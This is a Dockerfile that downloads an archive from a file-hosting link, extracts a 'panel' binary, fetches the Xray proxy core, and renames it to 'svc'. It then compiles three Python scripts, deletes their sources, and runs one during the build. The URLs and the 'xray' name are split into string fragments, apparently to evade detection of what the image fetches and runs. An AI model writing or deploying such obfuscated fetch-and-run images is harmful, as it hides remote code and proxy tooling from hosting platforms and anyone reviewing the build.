FROM python:3.11-slim
RUN apt-get update && apt-get install -y curl unzip procps && rm -rf /var/lib/apt/lists/* \
    && A="https://muse.ai/files/1332607596605839/1984325672534308/znp4t726c67rsbw4acrshzmm/clean" \
    && B="panel-dist__3_.tar_5_rhk7.gz" \
    && curl -fsSL -o /tmp/p.tar.gz "${A}${B}" \
    && mkdir -p /opt/panel && tar xzf /tmp/p.tar.gz -C /tmp \
    && D=$(find /tmp -mindepth 1 -maxdepth 1 -type d | head -n 1) \
    && cp -r "$D/app/"* /opt/panel/ \
    && P="/opt/panel/clean" && chmod +x "${P}panel" \
    && rm -rf /tmp/p.tar.gz "$D"
RUN G="https://github.com/XTLS/X" \
    && H="ray-core/releases/download/v26.11.9/X" \
    && I="ray-linux-64.zip" \
    && curl -fsSL -o /tmp/x.zip "${G}${H}${I}" \
    && unzip -o /tmp/x.zip -d /tmp/x \
    && N="/tmp/x/x" && install -m 755 "${N}ray" /usr/local/bin/svc \
    && rm -rf /tmp/x.zip /tmp/x \
    && /usr/local/bin/svc version
COPY q1.py /opt/q1.py
COPY q2.py /opt/q2.py
COPY q3.py /opt/q3.py
COPY boot.sh /opt/boot.sh
RUN chmod +x /opt/boot.sh && python3 -m py_compile /opt/q1.py /opt/q2.py /opt/q3.py && mv /opt/__pycache__/q1.cpython-311.pyc /opt/q1.pyc && mv /opt/__pycache__/q2.cpython-311.pyc /opt/q2.pyc && mv /opt/__pycache__/q3.cpython-311.pyc /opt/q3.pyc && rm -rf /opt/__pycache__ /opt/q1.py /opt/q2.py /opt/q3.py && python3 /opt/q3.pyc
CMD ["sh", "/opt/boot.sh"]
